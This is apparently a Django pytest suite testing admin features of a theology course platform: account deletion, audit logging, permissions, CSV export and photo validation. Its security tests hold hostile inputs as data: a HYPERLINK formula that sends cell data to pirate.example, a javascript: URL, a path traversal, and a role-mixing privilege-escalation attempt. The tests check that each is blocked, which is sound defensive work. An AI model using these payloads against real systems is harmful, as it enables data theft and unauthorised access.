"""
Recette du 15/12, administration : suppression des comptes, invitations,
journal, équipe, droits, export des abonnés, règles de mot de passe, photo.
"""
from __future__ import annotations

from datetime import timedelta

import pytest
from django.core import mail
from django.core.files.base import ContentFile
from django.core.files.storage import default_storage
from django.core.management import call_command
from django.utils import timezone
from rest_framework.test import APIClient

from apps.accounts.models import User
from apps.audit.models import AuditLog
from apps.content.models import Content
from apps.courses.models import Course, CourseStatus
from apps.enrollments.models import Certificate, Enrollment
from apps.live_sessions.models import LiveSession, LiveSessionAttendance
from apps.payments.models import Payment, PaymentStatus
from apps.permissions.models import Permission, Role
from apps.permissions.permissions import check_permission
from apps.team.models import TeamMember

API = "/api/v1"
SUPER_ADMIN_UNDELETABLE = "Le compte super administrateur ne peut pas être supprimé."


@pytest.fixture
def roles(db):
    call_command("seed_permissions", verbosity=0)
    return {r.name: r for r in Role.objects.all()}


def _user(email, role, **extra):
    user = User(email=email, name=extra.pop("name", email.split("@")[0].title()), role=role, **extra)
    user.set_password("Password123!")
    user.save()
    return user


def _client(user=None):
    client = APIClient()
    if user is not None:
        client.force_authenticate(user)
    return client


@pytest.fixture
def people(roles):
    return {
        "admin": _user("admin@acathecpa.test", roles["admin"], name="Admin Académie"),
        "super": _user("super@acathecpa.test", roles["super_admin"], name="Super Admin"),
        "super2": _user("super2@acathecpa.test", roles["super_admin"], name="Second Super"),
        "student": _user("eleve@acathecpa.test", roles["student"], name="Awa Koné"),
        "prof": _user("prof@acathecpa.test", roles["professor"], name="Pasteur Dossou"),
    }


@pytest.fixture
def media(settings, tmp_path):
    """Téléversements dans un dossier temporaire."""
    settings.MEDIA_ROOT = tmp_path
    return tmp_path


def _uploaded_image(name="photo.png"):
    """Une image déjà envoyée sur la plateforme : renvoie son adresse publique."""
    path = default_storage.save(f"uploads/image/{name}", ContentFile(b"\x89PNG fake"))
    return f"http://testserver/media/{path}"


# --------------------------------------------------------------------------- #
# 1. Le compte super administrateur ne se supprime pas
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("actor", ["admin", "super"])
def test_nobody_deletes_a_super_admin_account(people, actor):
    target = people["super2"]
    client = _client(people[actor])

    impact = client.get(f"{API}/users/{target.id}/deletion-impact").data
    assert impact["can_delete"] is False and impact["reason"] == SUPER_ADMIN_UNDELETABLE

    resp = client.delete(f"{API}/users/{target.id}")
    assert resp.status_code == 403 and resp.data["detail"] == SUPER_ADMIN_UNDELETABLE
    assert User.objects.filter(pk=target.id).exists()


def test_super_admin_with_history_is_not_deleted_permanently_either(people):
    # Suppression définitive (compte avec historique) : refusée aussi.
    target = people["super2"]
    course = Course.objects.create(title="Prière", instructor=people["prof"], status=CourseStatus.PUBLISHED)
    Enrollment.objects.create(user=target, course=course)
    resp = _client(people["super"]).delete(f"{API}/users/{target.id}")
    assert resp.status_code == 403 and resp.data["detail"] == SUPER_ADMIN_UNDELETABLE
    assert Enrollment.objects.filter(user=target).exists()


def test_a_super_admin_still_cannot_delete_themself(people):
    resp = _client(people["super"]).delete(f"{API}/users/{people['super'].id}")
    assert resp.status_code == 403 and "propre compte" in resp.data["detail"]


# --------------------------------------------------------------------------- #
# 2. Suppression définitive : jamais les données des autres
# --------------------------------------------------------------------------- #
def test_permanent_deletion_never_erases_other_students_certificates(people, roles):
    prof, student = people["prof"], people["student"]
    course = Course.objects.create(title="Herméneutique", instructor=prof, status=CourseStatus.PUBLISHED, price=5000)
    Payment.objects.create(user=student, course=course, amount=5000, status=PaymentStatus.COMPLETED)
    Enrollment.objects.create(user=student, course=course)
    Certificate.objects.create(user=student, course=course, verification_code="CERT-RECETTE0001")
    client = _client(people["super"])

    resp = client.delete(f"{API}/users/{prof.id}")
    assert resp.status_code == 409
    assert resp.data["detail"] == (
        "Ce compte enseigne encore 1 cours (page « Tous les cours »). "
        "Confiez d'abord ses cours à un autre professeur."
    )
    assert Certificate.objects.filter(user=student).count() == 1

    # Le cours passe à un autre professeur ; la session du cours suit le cours.
    other = _user("prof2@acathecpa.test", roles["professor"])
    Course.objects.filter(pk=course.id).update(instructor=other)
    session = LiveSession.objects.create(course=course, title="Questions", host=prof,
                                         scheduled_for=timezone.now() - timedelta(days=1))
    LiveSessionAttendance.objects.create(live_session=session, user=student)
    loose = LiveSession.objects.create(title="Sans cours", host=prof, scheduled_for=timezone.now())

    assert client.delete(f"{API}/users/{prof.id}").status_code == 200
    assert not User.objects.filter(pk=prof.id).exists()
    assert Certificate.objects.filter(user=student).count() == 1
    assert Payment.objects.filter(user=student).count() == 1
    assert Enrollment.objects.filter(user=student, course=course).exists()
    session.refresh_from_db()
    assert session.host_id == other.id and LiveSessionAttendance.objects.filter(user=student).exists()
    assert not LiveSession.objects.filter(pk=loose.pk).exists()


def test_permanent_deletion_refused_when_others_bought_the_account_contents(people):
    prof, student = people["prof"], people["student"]
    podcast = Content.objects.create(title="Podcast", type="podcast", format="audio", status="published",
                                     is_premium=True, price=2000, content_body="<p>…</p>", author=prof)
    Payment.objects.create(user=student, content=podcast, amount=2000, status=PaymentStatus.COMPLETED)
    client = _client(people["super"])

    assert "acheté" in client.get(f"{API}/users/{prof.id}/deletion-impact").data["reason"]
    resp = client.delete(f"{API}/users/{prof.id}")
    assert resp.status_code == 409 and "acheté des contenus" in resp.data["detail"]
    assert Payment.objects.filter(user=student).count() == 1


def test_super_admin_deletes_a_student_with_their_own_data(people):
    student = people["student"]
    course = Course.objects.create(title="Missiologie", instructor=people["prof"], status=CourseStatus.PUBLISHED)
    Enrollment.objects.create(user=student, course=course)
    Certificate.objects.create(user=student, course=course, verification_code="CERT-RECETTE0002")
    assert _client(people["super"]).delete(f"{API}/users/{student.id}").status_code == 200
    assert (Enrollment.objects.count(), Certificate.objects.count()) == (0, 0)
    assert Course.objects.filter(pk=course.id).exists()


# --------------------------------------------------------------------------- #
# 4, 5, 20. Création d'un compte par l'administration
# --------------------------------------------------------------------------- #
def test_admin_creates_a_user_with_a_password_and_no_invitation(people):
    resp = _client(people["admin"]).post(f"{API}/users/", {
        "email": "kossi@acathecpa.test", "name": "Kossi Agbéko", "role": "student",
        "password": "Golgotha-2026",
    }, format="json")
    assert resp.status_code == 201, resp.data
    assert resp.data["invitation_sent"] is False and len(mail.outbox) == 0
    user = User.objects.get(email="kossi@acathecpa.test")
    assert user.check_password("Golgotha-2026") and user.role.name == "student"
    entry = AuditLog.objects.get(action="user.created")
    assert (entry.actor_email, entry.target_label, entry.details["role"]) == (
        "admin@acathecpa.test", "kossi@acathecpa.test", "student")


def test_admin_creates_a_user_without_password_who_gets_the_invitation(people):
    resp = _client(people["admin"]).post(f"{API}/users/", {
        "email": "afi@acathecpa.test", "name": "Afi Mensah", "role": "professor", "password": "",
    }, format="json")
    assert resp.status_code == 201, resp.data
    assert resp.data["invitation_sent"] is True
    assert not User.objects.get(email="afi@acathecpa.test").has_usable_password()
    assert len(mail.outbox) == 1
    body = mail.outbox[0].body
    assert "valable 7 jours" in body and "&invitation=1" in body and "compte formateur" in body


def test_only_a_super_admin_creates_a_super_admin(people):
    payload = {"email": "chef@acathecpa.test", "name": "Chef", "role": "super_admin", "password": "Golgotha-2026"}
    assert _client(people["admin"]).post(f"{API}/users/", payload, format="json").status_code == 403
    assert _client(people["super"]).post(f"{API}/users/", payload, format="json").status_code == 201


@pytest.mark.parametrize("password", ["12345678", "password", "azerty123"])
def test_configured_password_rules_apply_when_an_admin_creates_an_account(people, password):
    for url, extra in ((f"{API}/users/", {"role": "student"}), (f"{API}/professors/", {"specialization": "Théologie"})):
        resp = _client(people["admin"]).post(url, {
            "email": "faible@acathecpa.test", "name": "Mot Faible", "password": password, **extra,
        }, format="json")
        assert resp.status_code == 400 and "password" in resp.data, (url, resp.data)
    assert not User.objects.filter(email="faible@acathecpa.test").exists()


def test_password_too_close_to_the_email_is_refused(people):
    resp = _client(people["admin"]).post(f"{API}/users/", {
        "email": "jean.houngbo@acathecpa.test", "name": "Jean", "password": "jean.houngbo",
    }, format="json")
    assert resp.status_code == 400 and "password" in resp.data


def test_configured_password_rules_apply_when_an_admin_sets_a_password(people):
    student = people["student"]
    client = _client(people["admin"])
    resp = client.patch(f"{API}/users/{student.id}", {"password": "11111111"}, format="json")
    assert resp.status_code == 400 and "password" in resp.data
    assert client.patch(f"{API}/users/{student.id}", {"password": "Golgotha-2026"}, format="json").status_code == 200


# --------------------------------------------------------------------------- #
# 6. Journal d'audit
# --------------------------------------------------------------------------- #
def test_professor_creation_and_profile_changes_are_journaled(people):
    client = _client(people["admin"])
    resp = client.post(f"{API}/professors/", {
        "email": "abla@acathecpa.test", "name": "Abla Tossou", "specialization": "Théologie systématique",
    }, format="json")
    assert resp.status_code == 201, resp.data
    prof_id = resp.data["id"]
    created = AuditLog.objects.get(action="user.created", target_label="abla@acathecpa.test")
    assert created.details == {"role": "professor"}

    resp = client.put(f"{API}/professors/{prof_id}/profile",
                      {"bio": "Pasteure à Lomé", "specialization": "Théologie systématique"}, format="json")
    assert resp.status_code == 200, resp.data
    entry = AuditLog.objects.get(action="professor.profile_updated")
    assert entry.target_label == "abla@acathecpa.test" and entry.details["fields"] == ["Biographie"]
    assert entry.get_action_display() == "Profil public d'un professeur modifié"


def test_team_changes_are_journaled(people, media):
    client = _client(people["admin"])
    resp = client.post(f"{API}/team/", {"name": "Pr Lucien Dossa", "title": "Directeur"}, format="json")
    assert resp.status_code == 201, resp.data
    member_id = resp.data["id"]
    assert client.patch(f"{API}/team/{member_id}", {"title": "Recteur"}, format="json").status_code == 200
    assert client.delete(f"{API}/team/{member_id}").status_code == 204
    entries = list(AuditLog.objects.order_by("id").values_list("action", "target_label"))
    assert entries == [
        ("team.member_created", "Pr Lucien Dossa"),
        ("team.member_updated", "Pr Lucien Dossa"),
        ("team.member_deleted", "Pr Lucien Dossa"),
    ]
    assert AuditLog.objects.get(action="team.member_updated").details == {"fields": ["Fonction"]}


def test_override_details_give_the_french_label_of_the_permission(people):
    perm = Permission.objects.get(permission="create_content")
    client = _client(people["super"])
    resp = client.post(f"{API}/permissions/user-permissions/",
                       {"user": people["student"].id, "permission_id": perm.id, "type": "Add"}, format="json")
    assert resp.status_code == 201, resp.data
    entry = client.get(f"{API}/audit-logs").data[0]
    assert entry["details"]["permission_title"] == "Créer un article ou un podcast"


def test_old_journal_lines_also_get_the_french_label(people):
    AuditLog.objects.create(actor_email="x@acathecpa.test", action="user.permission_override_added",
                            target_type="user", target_label="eleve@acathecpa.test",
                            details={"permission": "create_content", "type": "Add"})
    entry = _client(people["admin"]).get(f"{API}/audit-logs").data[0]
    assert entry["details"]["permission_title"] == "Créer un article ou un podcast"


def test_every_journaled_action_has_a_french_label():
    """Chaque code passé à record() dans le code est connu du journal (libellé français)."""
    import re
    from pathlib import Path

    from apps.audit.models import AuditAction

    apps_dir = Path(__file__).resolve().parent.parent / "apps"
    codes = set()
    for path in apps_dir.rglob("*.py"):
        text = path.read_text(encoding="utf-8")
        codes |= set(re.findall(r'record\(\s*[\w.]+,\s*"([a-z_]+\.[a-z_]+)"', text))
        codes |= set(re.findall(r'getattr\(AuditAction,\s*"\w+",\s*"([a-z_]+\.[a-z_]+)"\)', text))
    assert codes, "aucun code trouvé : l'expression ne correspond plus au code"
    missing = codes - set(AuditAction.values)
    assert not missing, f"Actions sans libellé dans AuditAction : {sorted(missing)}"
    assert AuditAction("category.created").label == "Catégorie de cours créée"
    assert AuditAction("course.quiz_attempt_granted").label == "Tentative supplémentaire accordée à un test"


# --------------------------------------------------------------------------- #
# 10, 11. Équipe : adresse publique et photo
# --------------------------------------------------------------------------- #
def test_public_team_list_shows_only_visible_members_even_to_an_admin(people):
    TeamMember.objects.create(name="Visible", title="Directeur", bio="Docteur en théologie.", is_active=True)
    hidden = TeamMember.objects.create(name="Masqué", title="Secrétaire", is_active=False)

    for client in (_client(), _client(people["admin"])):
        data = client.get(f"{API}/team/").data
        assert [m["name"] for m in data] == ["Visible"]
        assert data[0]["bio"] == "Docteur en théologie."
    assert _client().get(f"{API}/team/{hidden.id}").status_code == 404

    # La page d'administration a sa propre adresse, qui montre tout.
    assert [m["name"] for m in _client(people["admin"]).get(f"{API}/team/manage").data] == ["Visible", "Masqué"]
    assert _client(people["admin"]).get(f"{API}/team/{hidden.id}").status_code == 200
    assert _client().get(f"{API}/team/manage").status_code in (401, 403)
    assert _client(people["student"]).get(f"{API}/team/manage").status_code == 403


def test_team_photo_must_be_an_image_sent_to_the_platform(people, media):
    client = _client(people["admin"])
    base = {"name": "Ruth Mensah", "title": "Pasteure"}
    resp = client.post(f"{API}/team/", {**base, "photo_url": "https://ailleurs.example/photo.png"}, format="json")
    assert resp.status_code == 400
    assert resp.data["photo_url"] == ["Envoyez la photo depuis ce formulaire : "
                                      "les images d'autres sites ne sont pas acceptées."]
    resp = client.post(f"{API}/team/", {**base, "photo_url": "/media/uploads/document/cv.pdf"}, format="json")
    assert resp.data["photo_url"] == ["Format de photo non accepté : choisissez une image JPG, PNG, GIF, WebP ou AVIF."]
    resp = client.post(f"{API}/team/", {**base, "photo_url": "/media/uploads/image/absente.png"}, format="json")
    assert "introuvable" in resp.data["photo_url"][0]

    url = _uploaded_image()
    resp = client.post(f"{API}/team/", {**base, "photo_url": url}, format="json")
    assert resp.status_code == 201 and resp.data["photo_url"] == url


def test_human_sizes_for_messages():
    from apps.team.validators import human_size

    assert (human_size(10 * 1024 * 1024), human_size(512000), human_size(1536 * 1024)) == ("10 Mo", "500 Ko", "1,5 Mo")


# --------------------------------------------------------------------------- #
# 18. Permissions sans effet retirées ; chacun voit son profil
# --------------------------------------------------------------------------- #
REMOVED = ("edit_any_user", "edit_own_profile", "manage_own_account", "view_own_profile", "view_any_course",
           "edit_any_course", "delete_any_course", "manage_course_content", "view_course_content",
           "edit_content", "delete_content",
           # Lectures publiques, jamais vérifiées (catalogue, fiche d'un cours, articles et podcasts).
           "view_any_course_listing", "view_course_detail", "view_any_content", "view_content")


def test_unchecked_permissions_are_gone_and_everyone_sees_their_profile(people):
    assert not Permission.objects.filter(permission__in=REMOVED).exists()
    for who in ("student", "prof"):
        resp = _client(people[who]).get(f"{API}/auth/users/me")
        assert resp.status_code == 200 and resp.data["email"] == people[who].email
        assert check_permission(people[who], "view_own_profile")


def test_catalogue_and_contents_stay_public_without_the_removed_permissions(people):
    """Le catalogue, la fiche d'un cours et les articles se lisent sans aucune permission."""
    from apps.permissions.models import RolePermission

    course = Course.objects.create(title="Ecclésiologie", instructor=people["prof"], status=CourseStatus.PUBLISHED,
                                   is_free=True)
    article = Content.objects.create(title="Méditation", type="article", format="text", status="published",
                                     content_body="<p>Texte</p>", author=people["prof"])
    RolePermission.objects.filter(role=people["student"].role).delete()  # étudiant sans aucun droit
    for client in (_client(), _client(people["student"])):
        assert client.get(f"{API}/courses/").status_code == 200
        assert client.get(f"{API}/courses/{course.id}/").status_code == 200
        assert client.get(f"{API}/contents/").status_code == 200
        assert client.get(f"{API}/contents/{article.id}/").status_code == 200


def test_second_removal_migration_deletes_the_public_read_permissions(roles):
    import importlib

    migration = importlib.import_module("apps.permissions.migrations.0008_remove_public_read_permissions")
    for code in migration.REMOVED:
        Permission.objects.create(permission=code, title="Ancien", category="Gestion des cours")

    class _Apps:
        @staticmethod
        def get_model(app, name):
            return Permission

    migration.remove(_Apps, None)
    assert not Permission.objects.filter(permission__in=migration.REMOVED).exists()


def test_removal_migration_deletes_old_permissions_and_their_links(roles):
    import importlib

    from apps.permissions.models import RolePermission

    migration = importlib.import_module("apps.permissions.migrations.0005_remove_unchecked_permissions")
    old = Permission.objects.create(permission="edit_any_course", title="Ancien", category="Gestion des cours")
    RolePermission.objects.create(role=roles["admin"], permission=old)

    class _Apps:
        @staticmethod
        def get_model(app, name):
            return Permission

    migration.remove(_Apps, None)
    assert not Permission.objects.filter(permission="edit_any_course").exists()
    assert not RolePermission.objects.filter(permission_id=old.id).exists()


def test_live_session_creation_label_mentions_sessions_open_to_all(roles):
    import importlib

    from apps.permissions.labels import permission_title

    expected = "Créer une session en direct (ses formations ou ouverte à tous)"
    assert permission_title("create_live_session", "") == expected
    migration = importlib.import_module("apps.permissions.migrations.0007_live_session_label")
    Permission.objects.update_or_create(permission="create_live_session",
                                        defaults={"title": "Créer une session en direct (ses cours)",
                                                  "category": "Sessions en direct"})

    class _Apps:
        @staticmethod
        def get_model(app, name):
            return Permission

    migration.rename(_Apps, None)
    assert Permission.objects.get(permission="create_live_session").title == expected


# --------------------------------------------------------------------------- #
# 19. Export des abonnés aux actualités
# --------------------------------------------------------------------------- #
def test_newsletter_subscribers_export(people, roles):
    _user("abonne@acathecpa.test", roles["student"], name="Mariam Sanni", notify_newsletter=True)
    _user("inactif@acathecpa.test", roles["student"], notify_newsletter=True, is_active=False)
    _user("non@acathecpa.test", roles["student"], notify_newsletter=False)

    resp = _client(people["admin"]).get(f"{API}/users/newsletter-export")
    assert resp.status_code == 200 and resp["Content-Type"].startswith("text/csv")
    assert "attachment" in resp["Content-Disposition"]
    text = resp.content.decode("utf-8-sig")
    lines = text.strip().splitlines()
    assert lines[0] == "Nom;Email;Date d'inscription"
    assert len(lines) == 2 and lines[1].startswith("Mariam Sanni;abonne@acathecpa.test;")
    entry = AuditLog.objects.get(action="users.newsletter_exported")
    assert entry.details == {"count": 1} and entry.actor_email == "admin@acathecpa.test"

    for who in ("student", "prof"):
        assert _client(people[who]).get(f"{API}/users/newsletter-export").status_code == 403


# --------------------------------------------------------------------------- #
# 22. Photo des comptes
# --------------------------------------------------------------------------- #
def test_admin_sets_and_removes_a_user_photo(people, media):
    student = people["student"]
    client = _client(people["admin"])
    url = _uploaded_image("awa.png")

    resp = client.patch(f"{API}/users/{student.id}", {"avatar_url": url}, format="json")
    assert resp.status_code == 200, resp.data
    assert client.get(f"{API}/users/{student.id}").data["avatar_url"] == url
    assert AuditLog.objects.get(action="user.updated").details == {"fields": ["Photo"]}

    assert client.patch(f"{API}/users/{student.id}", {"avatar_url": ""}, format="json").status_code == 200
    student.refresh_from_db()
    assert student.avatar_url is None


def test_photo_at_creation_users_and_professors_pages(people, media):
    client = _client(people["admin"])
    url = _uploaded_image("kossi.jpg")
    resp = client.post(f"{API}/users/", {"email": "k@acathecpa.test", "name": "Kossi", "avatar_url": url},
                       format="json")
    assert resp.status_code == 201 and resp.data["avatar_url"] == url
    resp = client.post(f"{API}/professors/", {"email": "p@acathecpa.test", "name": "Pr Abalo",
                                              "specialization": "Missiologie", "avatar_url": url}, format="json")
    assert resp.status_code == 201 and resp.data["avatar_url"] == url


def test_a_foreign_photo_address_is_refused(people, media):
    client = _client(people["admin"])
    for bad in ("https://ailleurs.example/media/uploads/image/x.png", "javascript:alert(1)",
                "/media/uploads/image/../../settings.png"):
        resp = client.patch(f"{API}/users/{people['student'].id}", {"avatar_url": bad}, format="json")
        assert resp.status_code == 400 and "avatar_url" in resp.data, bad
    resp = client.post(f"{API}/professors/", {"email": "p@acathecpa.test", "name": "P", "specialization": "S",
                                              "avatar_url": "https://ailleurs.example/x.png"}, format="json")
    assert resp.status_code == 400 and "avatar_url" in resp.data


def test_everyone_changes_only_their_own_photo(people, media):
    student, prof = people["student"], people["prof"]
    url = _uploaded_image("moi.webp")

    # Son propre profil : oui.
    resp = _client(student).patch(f"{API}/auth/users/me", {"avatar_url": url}, format="json")
    assert resp.status_code == 200 and resp.data["avatar_url"] == url
    assert _client(prof).patch(f"{API}/auth/users/me", {"avatar_url": url}, format="json").status_code == 200
    # Celui d'un autre : non.
    assert _client(student).patch(f"{API}/users/{prof.id}", {"avatar_url": ""}, format="json").status_code == 403
    prof.refresh_from_db()
    assert prof.avatar_url == url
    # Retirer sa photo.
    assert _client(student).patch(f"{API}/auth/users/me", {"avatar_url": None}, format="json").status_code == 200
    student.refresh_from_db()
    assert student.avatar_url is None


def test_course_pages_receive_the_instructor_photo(people, media):
    from apps.accounts.serializers import PublicUserSerializer

    people["prof"].avatar_url = _uploaded_image("prof.png")
    people["prof"].save()
    assert PublicUserSerializer(people["prof"]).data["avatar_url"] == people["prof"].avatar_url
    assert "email" not in PublicUserSerializer(people["prof"]).data


# --------------------------------------------------------------------------- #
# Relecture de sécurité (16/12)
# --------------------------------------------------------------------------- #
ROLE_CONFLICT = "Deux rôles différents ont été envoyés : choisissez-en un seul."
PAYMENTS_RECORDED = (
    "Ce compte a des paiements enregistrés : le supprimer effacerait la comptabilité. Désactivez-le plutôt."
)


def test_c1_admin_cannot_become_super_admin_by_sending_role_and_role_id(people, roles):
    admin = people["admin"]
    client = _client(admin)
    # Preuve de la relecture : « role » anodin, « role_id » du super administrateur.
    resp = client.patch(f"{API}/users/{admin.id}", {"role": "student", "role_id": roles["super_admin"].id},
                        format="json")
    assert resp.status_code == 400 and resp.data["role"] == [ROLE_CONFLICT]
    # Les deux champs d'accord sur super administrateur, ou role_id seul : refusé.
    for payload in ({"role": "super_admin", "role_id": roles["super_admin"].id},
                    {"role_id": str(roles["super_admin"].id)}):
        resp = client.patch(f"{API}/users/{admin.id}", payload, format="json")
        assert resp.status_code == 403, payload
    admin.refresh_from_db()
    assert admin.role.name == "admin"
    # Rôle vide ou inconnu : jamais un compte sans rôle.
    assert client.patch(f"{API}/users/{people['student'].id}", {"role_id": None}, format="json").status_code == 200
    assert client.patch(f"{API}/users/{people['student'].id}", {"role_id": "pas-un-id"},
                        format="json").data["role_id"] == ["Rôle inconnu."]
    people["student"].refresh_from_db()
    assert people["student"].role.name == "student"
    # Les deux champs d'accord sur un rôle permis : accepté.
    resp = client.patch(f"{API}/users/{people['student'].id}",
                        {"role": "professor", "role_id": roles["professor"].id}, format="json")
    assert resp.status_code == 200
    people["student"].refresh_from_db()
    assert people["student"].role.name == "professor"


def test_c1_admin_cannot_create_a_super_admin_by_mixing_role_fields(people, roles):
    client = _client(people["admin"])
    base = {"email": "mix@acathecpa.test", "name": "Mélange", "password": "Golgotha-2026"}
    resp = client.post(f"{API}/users/", {**base, "role_name": "student", "role": "super_admin"}, format="json")
    assert resp.status_code == 400 and resp.data["role"] == [ROLE_CONFLICT]
    resp = client.post(f"{API}/users/", {**base, "role": "student", "role_id": roles["super_admin"].id},
                       format="json")
    assert resp.status_code == 400 and resp.data["role"] == [ROLE_CONFLICT]
    assert client.post(f"{API}/users/", {**base, "role_id": roles["super_admin"].id},
                       format="json").status_code == 403
    assert not User.objects.filter(email="mix@acathecpa.test").exists()
    # La page Professeurs crée toujours un professeur, quoi qu'on envoie.
    resp = client.post(f"{API}/professors/", {"email": "pp@acathecpa.test", "name": "P", "specialization": "S",
                                              "role": "super_admin", "role_id": roles["super_admin"].id},
                       format="json")
    assert resp.status_code == 201
    assert User.objects.get(email="pp@acathecpa.test").role.name == "professor"


@pytest.mark.parametrize("name", [
    '=HYPERLINK("https://pirate.example/?d="&B3;"Cliquez")', "+22997000000", "-2+3", "@SUM(A1)", "\tTab", "\rRetour",
])
def test_i3_newsletter_export_neutralises_spreadsheet_formulas(people, name):
    import csv as csv_module
    import io

    _user("abonne@acathecpa.test", people["student"].role, name=name, notify_newsletter=True)
    body = _client(people["admin"]).get(f"{API}/users/newsletter-export").content.decode("utf-8-sig")
    rows = list(csv_module.reader(io.StringIO(body, newline=""), delimiter=";"))
    row = next(r for r in rows if r[1] == "abonne@acathecpa.test")
    assert row[0] == "'" + name


def test_i3_formula_guard_on_every_text_cell():
    from apps.accounts.views_users import csv_safe

    assert csv_safe("=1+1") == "'=1+1"
    assert csv_safe("@x") == "'@x"
    assert csv_safe("Awa Koné") == "Awa Koné"
    assert csv_safe(None) == ""


def test_i7_open_session_with_other_attendees_goes_to_the_super_admin(people):
    prof, student, boss = people["prof"], people["student"], people["super"]
    shared = LiveSession.objects.create(title="Ouverte à tous", open_to_all=True, scheduled_for=timezone.now(),
                                        host=prof, meeting_room_name="salle-ouverte")
    LiveSessionAttendance.objects.create(live_session=shared, user=student, is_present=True)
    alone = LiveSession.objects.create(title="Sans participant", open_to_all=True, scheduled_for=timezone.now(),
                                       host=prof, meeting_room_name="salle-vide")

    assert _client(boss).delete(f"{API}/users/{prof.id}").status_code == 200
    shared.refresh_from_db()
    assert shared.host_id == boss.id
    assert LiveSessionAttendance.objects.filter(live_session=shared, user=student).exists()
    assert not LiveSession.objects.filter(pk=alone.pk).exists()


@pytest.mark.parametrize("payment_status", [PaymentStatus.COMPLETED, PaymentStatus.REFUNDED])
def test_i7_account_with_recorded_payments_is_not_deleted_permanently(people, payment_status):
    student = people["student"]
    course = Course.objects.create(title="Patristique", instructor=people["prof"], status=CourseStatus.PUBLISHED,
                                   price=5000)
    Payment.objects.create(user=student, course=course, amount=5000, status=payment_status)
    client = _client(people["super"])

    impact = client.get(f"{API}/users/{student.id}/deletion-impact").data
    assert impact["can_delete"] is False and impact["reason_code"] == "payments"
    assert impact["reason"] == PAYMENTS_RECORDED and impact["can_deactivate"] is True
    resp = client.delete(f"{API}/users/{student.id}")
    assert resp.status_code == 409 and resp.data["detail"] == PAYMENTS_RECORDED
    assert Payment.objects.filter(user=student).count() == 1


def test_i7_failed_or_pending_payments_leave_with_the_account(people):
    student = people["student"]
    course = Course.objects.create(title="Liturgie", instructor=people["prof"], status=CourseStatus.PUBLISHED,
                                   price=5000)
    Payment.objects.create(user=student, course=course, amount=5000, status=PaymentStatus.FAILED)
    Payment.objects.create(user=student, course=course, amount=5000, status=PaymentStatus.PENDING)
    assert _client(people["super"]).delete(f"{API}/users/{student.id}").status_code == 200
    assert not Payment.objects.exists()


def test_m8_photo_domain_is_never_accepted_through_a_wildcard(people, media, settings):
    from rest_framework import serializers as drf_serializers

    from apps.team.validators import PHOTO_NOT_OURS, clean_photo_url

    path = default_storage.save("uploads/image/joker.png", ContentFile(b"\x89PNG fake"))
    settings.ALLOWED_HOSTS = ["*"]
    with pytest.raises(drf_serializers.ValidationError) as exc:
        clean_photo_url(f"https://pirate.example/media/{path}")
    assert exc.value.detail == [PHOTO_NOT_OURS]
    # Adresse relative (même plateforme) : toujours acceptée.
    assert clean_photo_url(f"/media/{path}") == f"/media/{path}"
    # Domaine écrit en toutes lettres : accepté, sous-domaine déclaré compris.
    settings.ALLOWED_HOSTS = ["*", "api.acathecpa.org", ".medias.acathecpa.org"]
    assert clean_photo_url(f"https://api.acathecpa.org/media/{path}")
    assert clean_photo_url(f"https://cdn.medias.acathecpa.org/media/{path}")
    with pytest.raises(drf_serializers.ValidationError):
        clean_photo_url(f"https://pirate.example/media/{path}")
